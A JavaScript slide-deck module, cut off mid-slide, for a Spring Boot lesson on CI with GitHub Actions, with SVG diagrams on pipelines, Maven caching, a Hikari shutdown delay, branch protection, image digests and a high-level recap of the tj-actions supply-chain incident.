/**
 * sb-17-3 — Spring Boot · Chapter 17 · Lesson 17.3 "CI with GitHub Actions" (22 slides, EN).
 * Nguồn: ngu-canh/bai-web.html (LabFlow, đo thật trên máy dựng bài tháng 11/2026; SHA đọc bằng git ls-remote 24/11/2026).
 */
import { lamDeck, sql, java, yml, term, bang, two, three, cot, box, cards, icards, iconSvg, steps, kw, vsd, c } from './_sb-chung.mjs';

export const deck = {
  key: 'sb-17-3',
  code: 'SB 17.3',
  title: 'CI with GitHub Actions',
  sub: 'GitHub Actions · Testcontainers · Maven cache · digests · workflow security',
};

/* ── Inline SVG diagrams (all fonts >= 16px, labels verified against box width) ── */

/* 1. Everyday metaphor: chef's stove → clean test kitchen + inspector → printed menu */
const svgKitchen = () => `<svg viewBox="0 0 1110 280" width="1110" height="280" font-family="Arial">
  <defs>
    <marker id="m-kit" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#b85a2b"/></marker>
    <marker id="m-kit-g" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#2f7d4f"/></marker>
  </defs>
  <rect x="10" y="28" width="248" height="196" rx="14" fill="#eef4fa" stroke="#336791" stroke-width="3"/>
  <text x="134" y="80" text-anchor="middle" font-size="42">🧑‍🍳</text>
  <text x="134" y="122" text-anchor="middle" font-size="21" font-weight="800" fill="#245077">Chef’s home stove</text>
  <text x="134" y="152" text-anchor="middle" font-size="17" fill="#555">“Tasted fine at home”</text>
  <text x="134" y="182" text-anchor="middle" font-size="17" font-weight="700" fill="#336791">= developer PR</text>

  <line x1="262" y1="126" x2="346" y2="126" stroke="#b85a2b" stroke-width="3.5" marker-end="url(#m-kit)"/>
  <text x="304" y="110" text-anchor="middle" font-size="16" font-weight="700" fill="#b85a2b">new dish</text>
  <text x="304" y="150" text-anchor="middle" font-size="16" fill="#666">(PR)</text>

  <rect x="354" y="12" width="388" height="226" rx="14" fill="#fff7ef" stroke="#e08a1e" stroke-width="3.5"/>
  <text x="548" y="60" text-anchor="middle" font-size="36">⚖️ 🔍</text>
  <text x="548" y="98" text-anchor="middle" font-size="21" font-weight="800" fill="#b85a2b">Clean Test Kitchen + Inspector</text>
  <text x="548" y="126" text-anchor="middle" font-size="18" font-weight="700" fill="#262626">= Continuous Integration (CI)</text>
  <text x="548" y="156" text-anchor="middle" font-size="17" fill="#555">Same scales, same oven, every time</text>
  <rect x="376" y="176" width="164" height="40" rx="8" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2"/>
  <text x="458" y="202" text-anchor="middle" font-size="16" font-weight="700" fill="#1f6b40">✓ Pass → allow</text>
  <rect x="556" y="176" width="164" height="40" rx="8" fill="#fdf0ee" stroke="#c0392b" stroke-width="2"/>
  <text x="638" y="202" text-anchor="middle" font-size="16" font-weight="700" fill="#a52a1d">✗ Fail → reject</text>

  <line x1="746" y1="126" x2="844" y2="126" stroke="#2f7d4f" stroke-width="3.5" marker-end="url(#m-kit-g)"/>
  <text x="795" y="90" text-anchor="middle" font-size="16" font-weight="700" fill="#1f6b40">Branch</text>
  <text x="795" y="108" text-anchor="middle" font-size="16" font-weight="700" fill="#1f6b40">protection</text>
  <text x="795" y="150" text-anchor="middle" font-size="16" fill="#555">green only</text>

  <rect x="852" y="28" width="248" height="196" rx="14" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="3"/>
  <text x="976" y="80" text-anchor="middle" font-size="42">📋</text>
  <text x="976" y="122" text-anchor="middle" font-size="21" font-weight="800" fill="#1f6b40">Printed Menu</text>
  <text x="976" y="152" text-anchor="middle" font-size="18" font-weight="700" fill="#2f7d4f">= main branch</text>
  <text x="976" y="182" text-anchor="middle" font-size="17" fill="#555">rejected dishes stay out</text>

  <text x="555" y="268" text-anchor="middle" font-size="18" font-weight="700" fill="#404040">However senior the chef, a dish rejected by the inspector never goes on the menu.</text>
</svg>`;

/* 2. Two-job LabFlow CI pipeline overview */
const svgPipeline = () => `<svg viewBox="0 0 1110 340" width="1110" height="340" font-family="Arial">
  <defs><marker id="m-pipe" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#b85a2b"/></marker></defs>
  <rect x="10" y="34" width="208" height="114" rx="12" fill="#fff7ef" stroke="#e08a1e" stroke-width="2.5"/>
  <text x="114" y="68" text-anchor="middle" font-size="20" font-weight="800" fill="#b85a2b">Pull Request</text>
  <text x="114" y="96" text-anchor="middle" font-size="16" font-family="Menlo,monospace" fill="#404040">on: pull_request</text>
  <text x="114" y="124" text-anchor="middle" font-size="16" fill="#666">cancel-in-progress</text>

  <rect x="10" y="186" width="208" height="114" rx="12" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="114" y="220" text-anchor="middle" font-size="20" font-weight="800" fill="#1f6b40">Push to main</text>
  <text x="114" y="248" text-anchor="middle" font-size="16" font-family="Menlo,monospace" fill="#404040">on: push [main]</text>
  <text x="114" y="276" text-anchor="middle" font-size="16" fill="#666">re-tests after merge</text>

  <path d="M218,91 L262,140" stroke="#b85a2b" stroke-width="3" marker-end="url(#m-pipe)"/>
  <path d="M218,243 L262,196" stroke="#b85a2b" stroke-width="3" marker-end="url(#m-pipe)"/>

  <rect x="268" y="14" width="368" height="312" rx="14" fill="#eef4fa" stroke="#336791" stroke-width="3"/>
  <text x="452" y="46" text-anchor="middle" font-size="21" font-weight="800" fill="#245077">Job 1: test</text>
  <text x="452" y="70" text-anchor="middle" font-size="16" fill="#555">ubuntu-24.04 · contents: read</text>
  <rect x="286" y="86" width="332" height="46" rx="8" fill="#fff" stroke="#336791" stroke-width="1.8"/>
  <text x="452" y="115" text-anchor="middle" font-size="16" font-weight="700" fill="#262626">1. actions/checkout (SHA-pinned)</text>
  <rect x="286" y="142" width="332" height="46" rx="8" fill="#fff" stroke="#336791" stroke-width="1.8"/>
  <text x="452" y="171" text-anchor="middle" font-size="16" font-weight="700" fill="#262626">2. setup-java: Temurin 21 + cache</text>
  <rect x="286" y="198" width="332" height="46" rx="8" fill="#fff" stroke="#336791" stroke-width="1.8"/>
  <text x="452" y="227" text-anchor="middle" font-size="16" font-weight="700" fill="#262626">3. mvn -B -ntp verify (PG + Redis)</text>
  <rect x="286" y="254" width="332" height="46" rx="8" fill="#fffaf5" stroke="#e08a1e" stroke-width="1.8"/>
  <text x="452" y="283" text-anchor="middle" font-size="16" font-weight="700" fill="#9a4a12">4. upload-artifact if: failure()</text>

  <line x1="640" y1="170" x2="746" y2="170" stroke="#b85a2b" stroke-width="3.5" marker-end="url(#m-pipe)"/>
  <text x="693" y="144" text-anchor="middle" font-size="16" font-weight="800" fill="#b85a2b">needs: test</text>
  <text x="693" y="196" text-anchor="middle" font-size="16" font-weight="700" fill="#1f6b40">main only</text>

  <rect x="754" y="14" width="346" height="312" rx="14" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="3"/>
  <text x="927" y="46" text-anchor="middle" font-size="21" font-weight="800" fill="#1f6b40">Job 2: image</text>
  <text x="927" y="70" text-anchor="middle" font-size="16" fill="#555">ubuntu-24.04 · + packages: write</text>
  <rect x="772" y="86" width="310" height="46" rx="8" fill="#fff" stroke="#2f7d4f" stroke-width="1.8"/>
  <text x="927" y="115" text-anchor="middle" font-size="16" font-weight="700" fill="#262626">1. actions/checkout (SHA-pinned)</text>
  <rect x="772" y="142" width="310" height="46" rx="8" fill="#fff" stroke="#2f7d4f" stroke-width="1.8"/>
  <text x="927" y="171" text-anchor="middle" font-size="16" font-weight="700" fill="#262626">2. docker/setup-buildx-action</text>
  <rect x="772" y="198" width="310" height="46" rx="8" fill="#fff" stroke="#2f7d4f" stroke-width="1.8"/>
  <text x="927" y="227" text-anchor="middle" font-size="16" font-weight="700" fill="#262626">3. docker/login-action (ghcr.io)</text>
  <rect x="772" y="254" width="310" height="46" rx="8" fill="#fff" stroke="#2f7d4f" stroke-width="1.8"/>
  <text x="927" y="283" text-anchor="middle" font-size="16" font-weight="700" fill="#1f6b40">4. build-push → api:&lt;sha&gt;</text>
</svg>`;

/* 3. Local runner reproduction architecture */
const svgRunner = () => `<svg viewBox="0 0 1110 208" width="1110" height="208" font-family="Arial">
  <defs>
    <marker id="m-run" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#b85a2b"/></marker>
    <marker id="m-run-g" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#2f7d4f"/></marker>
  </defs>
  <rect x="10" y="16" width="234" height="176" rx="12" fill="#fff7ef" stroke="#e08a1e" stroke-width="2.5"/>
  <text x="127" y="50" text-anchor="middle" font-size="20" font-weight="800" fill="#b85a2b">Fresh git clone</text>
  <text x="127" y="84" text-anchor="middle" font-size="16" fill="#404040">committed files only</text>
  <text x="127" y="114" text-anchor="middle" font-size="16" fill="#666">no .env · no target/</text>
  <text x="127" y="144" text-anchor="middle" font-size="16" fill="#666">no IntelliJ settings</text>
  <text x="127" y="174" text-anchor="middle" font-size="16" font-weight="700" fill="#9a4a12">= actions/checkout</text>

  <line x1="248" y1="104" x2="302" y2="104" stroke="#b85a2b" stroke-width="3" marker-end="url(#m-run)"/>
  <text x="275" y="90" text-anchor="middle" font-size="16" font-weight="700" fill="#b85a2b">/w</text>

  <rect x="308" y="8" width="400" height="192" rx="14" fill="#eef4fa" stroke="#336791" stroke-width="3"/>
  <text x="508" y="42" text-anchor="middle" font-size="21" font-weight="800" fill="#245077">Clean Runner Container</text>
  <text x="508" y="72" text-anchor="middle" font-size="16" font-family="Menlo,monospace" fill="#404040">maven:3.9-eclipse-temurin-21</text>
  <text x="508" y="102" text-anchor="middle" font-size="17" fill="#555">2 GB RAM · 2 CPUs · -Xmx768m</text>
  <rect x="358" y="124" width="300" height="48" rx="8" fill="#1e1e1e"/>
  <text x="508" y="155" text-anchor="middle" font-size="18" font-family="Menlo,monospace" font-weight="700" fill="#7ee787">mvn -B -ntp verify</text>

  <line x1="712" y1="54" x2="798" y2="54" stroke="#2f7d4f" stroke-width="3" marker-end="url(#m-run-g)"/>
  <text x="755" y="40" text-anchor="middle" font-size="16" font-weight="700" fill="#1f6b40">~/.m2</text>
  <rect x="805" y="8" width="295" height="88" rx="12" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="952" y="42" text-anchor="middle" font-size="19" font-weight="800" fill="#1f6b40">Volume: sb-c17-m2</text>
  <text x="952" y="72" text-anchor="middle" font-size="16" fill="#555">empty = miss · kept = hit</text>

  <line x1="712" y1="154" x2="798" y2="154" stroke="#b85a2b" stroke-width="3" marker-end="url(#m-run)"/>
  <text x="755" y="140" text-anchor="middle" font-size="16" font-weight="700" fill="#b85a2b">Docker</text>
  <rect x="805" y="112" width="295" height="88" rx="12" fill="#fffaf5" stroke="#b85a2b" stroke-width="2.5"/>
  <text x="952" y="146" text-anchor="middle" font-size="19" font-weight="800" fill="#b85a2b">Host Docker Daemon</text>
  <text x="952" y="176" text-anchor="middle" font-size="16" fill="#555">Testcontainers: PG 16 + Redis 7</text>
</svg>`;

/* 4. Cold vs Warm vs Fixed bar chart */
const svgCacheBars = () => `<svg viewBox="0 0 1110 198" width="1110" height="198" font-family="Arial">
  <line x1="295" y1="8" x2="295" y2="170" stroke="#bfbfbf" stroke-width="2"/>
  <line x1="295" y1="170" x2="880" y2="170" stroke="#bfbfbf" stroke-width="2"/>

  <text x="283" y="44" text-anchor="end" font-size="18" font-weight="700" fill="#a52a1d">Run 1 · Cold (empty ~/.m2)</text>
  <rect x="295" y="18" width="521" height="36" rx="6" fill="#c0392b"/>
  <text x="828" y="43" font-size="18" font-weight="800" fill="#a52a1d">133.5 s (149 MB downloaded)</text>

  <text x="283" y="98" text-anchor="end" font-size="18" font-weight="700" fill="#9a4a12">Run 2 · Warm (cache hit)</text>
  <rect x="295" y="72" width="268" height="36" rx="6" fill="#e08a1e"/>
  <text x="575" y="97" font-size="18" font-weight="800" fill="#9a4a12">68.8 s (includes 30 s shutdown pause!)</text>

  <text x="283" y="152" text-anchor="end" font-size="18" font-weight="700" fill="#1f6b40">Run 3 · Warm + Hikari fix</text>
  <rect x="295" y="126" width="169" height="36" rx="6" fill="#2f7d4f"/>
  <text x="476" y="151" font-size="18" font-weight="800" fill="#1f6b40">43.3 s (−68% vs cold · 0 warnings)</text>

  <text x="295" y="192" text-anchor="middle" font-size="16" fill="#777">0 s</text>
  <text x="490" y="192" text-anchor="middle" font-size="16" fill="#777">50 s</text>
  <text x="685" y="192" text-anchor="middle" font-size="16" fill="#777">100 s</text>
  <text x="841" y="192" text-anchor="middle" font-size="16" fill="#777">140 s</text>
</svg>`;

/* 5. Shutdown sequence causing the 30s Surefire kill warning */
const svgShutdown = () => `<svg viewBox="0 0 1110 210" width="1110" height="210" font-family="Arial">
  <defs>
    <marker id="m-sd" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#b85a2b"/></marker>
    <marker id="m-sd-r" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#c0392b"/></marker>
  </defs>
  <rect x="8" y="18" width="190" height="136" rx="12" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="103" y="52" text-anchor="middle" font-size="18" font-weight="800" fill="#1f6b40">1. Tests pass</text>
  <text x="103" y="84" text-anchor="middle" font-size="16" fill="#404040">16 / 16 green</text>
  <text x="103" y="114" text-anchor="middle" font-size="16" fill="#555">Surefire calls</text>
  <text x="103" y="138" text-anchor="middle" font-size="16" font-family="Menlo,monospace" fill="#1f6b40">System.exit(0)</text>

  <line x1="200" y1="86" x2="228" y2="86" stroke="#b85a2b" stroke-width="3" marker-end="url(#m-sd)"/>

  <rect x="234" y="18" width="190" height="136" rx="12" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <text x="329" y="52" text-anchor="middle" font-size="18" font-weight="800" fill="#245077">2. PG stops</text>
  <text x="329" y="84" text-anchor="middle" font-size="16" fill="#404040">Testcontainers</text>
  <text x="329" y="114" text-anchor="middle" font-size="16" fill="#555">already stopped</text>
  <text x="329" y="138" text-anchor="middle" font-size="16" font-weight="700" fill="#245077">PostgreSQL</text>

  <line x1="426" y1="86" x2="454" y2="86" stroke="#b85a2b" stroke-width="3" marker-end="url(#m-sd)"/>

  <rect x="460" y="18" width="190" height="136" rx="12" fill="#fff7ef" stroke="#e08a1e" stroke-width="2.5"/>
  <text x="555" y="52" text-anchor="middle" font-size="18" font-weight="800" fill="#b85a2b">3. Spring hook</text>
  <text x="555" y="84" text-anchor="middle" font-size="16" fill="#404040">Modulith registry</text>
  <text x="555" y="114" text-anchor="middle" font-size="16" fill="#555">runs .destroy()</text>
  <text x="555" y="138" text-anchor="middle" font-size="16" fill="#9a4a12">queries events DB</text>

  <line x1="652" y1="86" x2="680" y2="86" stroke="#c0392b" stroke-width="3" marker-end="url(#m-sd-r)"/>

  <rect x="686" y="18" width="190" height="136" rx="12" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <text x="781" y="52" text-anchor="middle" font-size="18" font-weight="800" fill="#a52a1d">4. Hikari waits</text>
  <text x="781" y="84" text-anchor="middle" font-size="16" font-family="Menlo,monospace" fill="#404040">getConnection()</text>
  <text x="781" y="114" text-anchor="middle" font-size="16" fill="#555">default timeout:</text>
  <text x="781" y="138" text-anchor="middle" font-size="17" font-weight="800" fill="#c0392b">30 seconds!</text>

  <line x1="878" y1="86" x2="906" y2="86" stroke="#c0392b" stroke-width="3" marker-end="url(#m-sd-r)"/>

  <rect x="912" y="18" width="190" height="136" rx="12" fill="#fdf0ee" stroke="#c0392b" stroke-width="3"/>
  <text x="1007" y="52" text-anchor="middle" font-size="18" font-weight="800" fill="#a52a1d">5. JVM killed</text>
  <text x="1007" y="84" text-anchor="middle" font-size="16" fill="#404040">Surefire gives up</text>
  <text x="1007" y="114" text-anchor="middle" font-size="16" fill="#555">prints [ERROR]</text>
  <text x="1007" y="138" text-anchor="middle" font-size="16" font-weight="800" fill="#c0392b">30 s lost every PR</text>

  <text x="555" y="194" text-anchor="middle" font-size="18" font-weight="700" fill="#404040">Read the thread dump bottom-up: Modulith queries a stopped PostgreSQL while shutting down.</text>
</svg>`;

/* 6. Branch protection blocking a red PR */
const svgBranchProt = () => `<svg viewBox="0 0 1110 184" width="1110" height="184" font-family="Arial">
  <defs>
    <marker id="m-bp" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#b85a2b"/></marker>
    <marker id="m-bp-r" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#c0392b"/></marker>
  </defs>
  <rect x="10" y="18" width="232" height="114" rx="12" fill="#eef4fa" stroke="#336791" stroke-width="2.5"/>
  <text x="126" y="50" text-anchor="middle" font-size="19" font-weight="800" fill="#245077">PR: pr-15-ngay</text>
  <text x="126" y="82" text-anchor="middle" font-size="16" fill="#404040">BR-04: 14 → 15 days</text>
  <text x="126" y="110" text-anchor="middle" font-size="16" fill="#666">spec &amp; test untouched</text>

  <line x1="244" y1="75" x2="290" y2="75" stroke="#b85a2b" stroke-width="3" marker-end="url(#m-bp)"/>

  <rect x="296" y="18" width="238" height="114" rx="12" fill="#fdf0ee" stroke="#c0392b" stroke-width="3"/>
  <text x="415" y="50" text-anchor="middle" font-size="19" font-weight="800" fill="#a52a1d">CI test job: RED</text>
  <text x="415" y="82" text-anchor="middle" font-size="16" fill="#404040">QuyTacDatTest fails</text>
  <text x="415" y="110" text-anchor="middle" font-size="16" font-weight="700" fill="#c0392b">Maven exit code = 1</text>

  <line x1="536" y1="75" x2="582" y2="75" stroke="#c0392b" stroke-width="3" marker-end="url(#m-bp-r)"/>

  <rect x="588" y="10" width="282" height="130" rx="12" fill="#fff7ef" stroke="#e08a1e" stroke-width="3"/>
  <text x="729" y="42" text-anchor="middle" font-size="19" font-weight="800" fill="#b85a2b">🛡️ Branch Protection</text>
  <text x="729" y="72" text-anchor="middle" font-size="16" fill="#404040">Require status check: test</text>
  <text x="729" y="98" text-anchor="middle" font-size="16" fill="#404040">Require PR before merge</text>
  <text x="729" y="124" text-anchor="middle" font-size="16" fill="#666">+ CODEOWNERS (Ch 18)</text>

  <line x1="872" y1="75" x2="940" y2="75" stroke="#c0392b" stroke-width="3" stroke-dasharray="6 5"/>
  <circle cx="906" cy="75" r="18" fill="#c0392b"/>
  <text x="906" y="82" text-anchor="middle" font-size="20" font-weight="800" fill="#fff">✗</text>

  <rect x="946" y="18" width="154" height="114" rx="12" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2.5" stroke-dasharray="7 5"/>
  <text x="1023" y="56" text-anchor="middle" font-size="22" font-weight="800" fill="#1f6b40">main</text>
  <text x="1023" y="86" text-anchor="middle" font-size="16" fill="#555">protected</text>
  <text x="1023" y="114" text-anchor="middle" font-size="16" font-weight="700" fill="#c0392b">merge locked</text>

  <text x="555" y="170" text-anchor="middle" font-size="18" font-weight="700" fill="#404040">Intentional change? Update spec + test in the same PR. Mistake? Caught in minutes, not by students.</text>
</svg>`;

/* 7. Mutable tag (:latest) vs immutable digest (@sha256:...) */
const svgTagDigest = () => `<svg viewBox="0 0 1110 190" width="1110" height="190" font-family="Arial">
  <defs>
    <marker id="m-td-r" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#c0392b"/></marker>
    <marker id="m-td-g" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#2f7d4f"/></marker>
  </defs>
  <rect x="10" y="8" width="532" height="174" rx="14" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <text x="276" y="38" text-anchor="middle" font-size="20" font-weight="800" fill="#a52a1d">✗ Mutable Tag (:latest) — moves silently</text>
  <rect x="26" y="76" width="120" height="48" rx="8" fill="#fff" stroke="#c0392b" stroke-width="2"/>
  <text x="86" y="107" text-anchor="middle" font-size="18" font-family="Menlo,monospace" font-weight="700" fill="#a52a1d">:latest</text>
  <path d="M148,92 L242,74" stroke="#999" stroke-width="2.5" stroke-dasharray="5 5"/>
  <text x="195" y="68" text-anchor="middle" font-size="16" fill="#777">before</text>
  <rect x="248" y="50" width="276" height="46" rx="8" fill="#fff" stroke="#aaa" stroke-width="1.8" stroke-dasharray="5 4"/>
  <text x="386" y="79" text-anchor="middle" font-size="16" font-family="Menlo,monospace" fill="#777">sha256:6ba35387… (tested)</text>
  <path d="M148,110 L242,138" stroke="#c0392b" stroke-width="3" marker-end="url(#m-td-r)"/>
  <text x="192" y="152" text-anchor="middle" font-size="16" font-weight="700" fill="#c0392b">moved!</text>
  <rect x="248" y="114" width="276" height="48" rx="8" fill="#fff" stroke="#c0392b" stroke-width="2.5"/>
  <text x="386" y="144" text-anchor="middle" font-size="16" font-family="Menlo,monospace" font-weight="700" fill="#a52a1d">sha256:cf974c3d… (new!)</text>

  <rect x="568" y="8" width="532" height="174" rx="14" fill="#f1f9f4" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="834" y="38" text-anchor="middle" font-size="20" font-weight="800" fill="#1f6b40">✓ Immutable Digest (@sha256:…) — locked</text>
  <rect x="586" y="66" width="144" height="58" rx="8" fill="#fff" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="658" y="92" text-anchor="middle" font-size="17" font-family="Menlo,monospace" font-weight="700" fill="#1f6b40">:987c92a</text>
  <text x="658" y="114" text-anchor="middle" font-size="16" font-family="Menlo,monospace" fill="#555">@sha256</text>
  <line x1="734" y1="95" x2="808" y2="95" stroke="#2f7d4f" stroke-width="3.5" marker-end="url(#m-td-g)"/>
  <rect x="816" y="64" width="268" height="62" rx="8" fill="#fff" stroke="#2f7d4f" stroke-width="2.5"/>
  <text x="950" y="92" text-anchor="middle" font-size="16" font-family="Menlo,monospace" font-weight="700" fill="#1f6b40">sha256:6ba35387…</text>
  <text x="950" y="116" text-anchor="middle" font-size="16" fill="#555">exact build CI tested</text>
  <text x="834" y="162" text-anchor="middle" font-size="17" font-weight="700" fill="#1f6b40">Content hash can never point to another image.</text>
</svg>`;

/* 8. Hacker corner: tj-actions/changed-files supply-chain attack (March 2025) */
const svgTjActions = () => `<svg viewBox="0 0 1110 220" width="1110" height="220" font-family="Arial">
  <defs><marker id="m-atk" viewBox="0 0 10 10" refX="9" refY="5" markerWidth="7" markerHeight="7" orient="auto"><path d="M0,0 L10,5 L0,10 z" fill="#c0392b"/></marker></defs>
  <rect x="8" y="14" width="244" height="156" rx="12" fill="#fff7ef" stroke="#e08a1e" stroke-width="2.5"/>
  <text x="130" y="46" text-anchor="middle" font-size="19" font-weight="800" fill="#b85a2b">1. Earlier breach</text>
  <text x="130" y="78" text-anchor="middle" font-size="16" font-family="Menlo,monospace" fill="#262626">reviewdog/action-setup</text>
  <text x="130" y="108" text-anchor="middle" font-size="16" font-weight="700" fill="#9a4a12">CVE-2025-30154</text>
  <text x="130" y="140" text-anchor="middle" font-size="16" fill="#555">GitHub token stolen</text>

  <line x1="254" y1="92" x2="280" y2="92" stroke="#c0392b" stroke-width="3" marker-end="url(#m-atk)"/>

  <rect x="286" y="14" width="258" height="156" rx="12" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <text x="415" y="46" text-anchor="middle" font-size="19" font-weight="800" fill="#a52a1d">2. 14 March 2025</text>
  <text x="415" y="78" text-anchor="middle" font-size="16" font-family="Menlo,monospace" fill="#262626">tj-actions/changed-files</text>
  <text x="415" y="108" text-anchor="middle" font-size="16" font-weight="700" fill="#c0392b">CVE-2025-30066</text>
  <text x="415" y="140" text-anchor="middle" font-size="16" font-weight="700" fill="#404040">v35, v44 tags moved</text>

  <line x1="546" y1="92" x2="572" y2="92" stroke="#c0392b" stroke-width="3" marker-end="url(#m-atk)"/>

  <rect x="578" y="14" width="244" height="156" rx="12" fill="#fdf0ee" stroke="#c0392b" stroke-width="2.5"/>
  <text x="700" y="46" text-anchor="middle" font-size="19" font-weight="800" fill="#a52a1d">3. ~23,000 repos</text>
  <text x="700" y="78" text-anchor="middle" font-size="16" fill="#404040">workflows using @v44</text>
  <text x="700" y="108" text-anchor="middle" font-size="16" fill="#404040">silently ran the</text>
  <text x="700" y="140" text-anchor="middle" font-size="16" font-weight="800" fill="#c0392b">malicious commit</text>

  <line x1="824" y1="92" x2="850" y2="92" stroke="#c0392b" stroke-width="3" marker-end="url(#m-atk)"/>

  <rect x="856" y="14" width="246" height="156" rx="12" fill="#fdf0ee" stroke="#c0392b" stroke-width="3.5"/>
  <text x="979" y="46" text-anchor="middle" font-size="19" font-weight="800" fill="#a52a1d">4. Secrets leaked</text>
  <text x="979" y="78" text-anchor="middle" font-size="16" fill="#404040">dumped runner RAM</text>
  <text x="979" y="108" text-anchor="middle" font-size="16" fill="#404040">printed secrets into</text>
  <text x="979" y="140" text-anchor="middle" font-size="16" font-weight="800" fill="#c0392b">public build logs!</text>

  <text x="555" y="204" text-anchor="middle" font-size="18" font-weight="700" fill="#404040">None of those 23,000 teams touched their own repo — moving a mutable tag ran the attack.</text>
</svg>`;

/* ── Thin-stroke SVG icons for icards ── */
const icGear = iconSvg('<circle cx="12" cy="12" r="3"/><path d="M19.4 15a1.65 1.65 0 0 0 .33 1.82l.06.06a2 2 0 1 1-2.83 2.83l-.06-.06a1.65 1.65 0 0 0-1.82-.33 1.65 1.65 0 0 0-1 1.51V21a2 2 0 1 1-4 0v-.09A1.65 1.65 0 0 0 9 19.4a1.65 1.65 0 0 0-1.82.33l-.06.06a2 2 0 1 1-2.83-2.83l.06-.06a1.65 1.65 0 0 0 .33-1.82 1.65 1.65 0 0 0-1.51-1H3a2 2 0 1 1 0-4h.09A1.65 1.65 0 0 0 4.6 9a1.65 1.65 0 0 0-.33-1.82l-.06-.06a2 2 0 1 1 2.83-2.83l.06.06a1.65 1.65 0 0 0 1.82.33H9a1.65 1.65 0 0 0 1-1.51V3a2 2 0 1 1 4 0v.09a1.65 1.65 0 0 0 1 1.51 1.65 1.65 0 0 0 1.82-.33l.06-.06a2 2 0 1 1 2.83 2.83l-.06.06a1.65 1.65 0 0 0-.33 1.82V9c.26.6.85 1 1.51 1H21a2 2 0 1 1 0 4h-.09a1.65 1.65 0 0 0-1.51 1z"/>', '#336791');
const icClock = iconSvg('<circle cx="12" cy="12" r="9"/><polyline points="12 7 12 12 15 15"/>', '#e08a1e');
const icBug = iconSvg('<path d="M8 2l1.88 1.88M14.12 3.88L16 2"/><path d="M9 7.13v-1a3 3 0 1 1 6 0v1"/><path d="M12 20c-3.3 0-6-2.7-6-6v-3a4 4 0 0 1 4-4h4a4 4 0 0 1 4 4v3c0 3.3-2.7 6-6 6z"/><path d="M12 20v-9M6.5 13H3M21 13h-3.5M6 17l-2.5 2M18 17l2.5 2"/>', '#c0392b');
const icShield = iconSvg('<path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/><polyline points="9 12 11 14 15 10"/>', '#2f7d4f');
const icBox = iconSvg('<path d="M21 16V8a2 2 0 0 0-1-1.73l-7-4a2 2 0 0 0-2 0l-7 4A2 2 0 0 0 3 8v8a2 2 0 0 0 1 1.73l7 4a2 2 0 0 0 2 0l7-4A2 2 0 0 0 21 16z"/><polyline points="3.27 6.96 12 12.01 20.73 6.96"/><line x1="12" y1="22.08" x2="12" y2="12"/>', '#336791');
const icLock = iconSvg('<rect x="3" y="11" width="18" height="11" rx="2" ry="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/>', '#b85a2b');

export const slides = lamDeck({ chuong: 'Chapter 17 — Docker and CI', bai: '17.3' }, [
  /* 1. Cover */
  {
    cover: true,
    t: 'CI with GitHub Actions',
    sub: 'Automate tests, block red PRs, push immutable images<br>&amp; harden workflows against supply-chain attacks.',
  },

  /* 2. Learning goals */
  {
    t: 'What you will get from this lesson',
    body: `${icards([
      [icGear, 'ci.yml line by line', 'Triggers, least-privilege token, concurrency, SHA pins, Maven cache &amp; image push.'],
      [icClock, 'Clean runner measured', 'Reproduce a GitHub runner locally: cold <b>133.5 s</b> vs cached <b>68.8 s</b> with Testcontainers.'],
      [icBug, 'Find hidden 30 s pauses', 'Use ' + c('jcmd Thread.print') + ' to catch Hikari waiting on a stopped DB → <b>43.3 s</b>.'],
      [icShield, 'Block red PRs', 'Enforce ' + c('mvn verify') + ' with branch protection so broken rules never reach ' + c('main') + '.'],
      [icBox, 'Digests &amp; Dependabot', 'Why ' + c(':latest') + ' drifts, deploying by ' + c('sha256') + ' digest, and grouped weekly updates.'],
      [icLock, 'Harden workflows', 'Catch script injection with ' + c('actionlint') + ', avoid ' + c('pull_request_target') + ', learn from <b>tj-actions</b> (2025).'],
    ], 3, { fs: 18 })}
    ${box('The one rule of Continuous Integration', 'Every change, before it reaches ' + c('main') + ', is built and tested on a <b>clean machine</b> with the exact same commands every time — turning “it worked on my laptop” into “the PR is green”.', 'lam')}`,
  },

  /* 3. Everyday metaphor */
  {
    t: 'Everyday picture first: the test kitchen inspector',
    body: `${svgKitchen()}
    ${two(
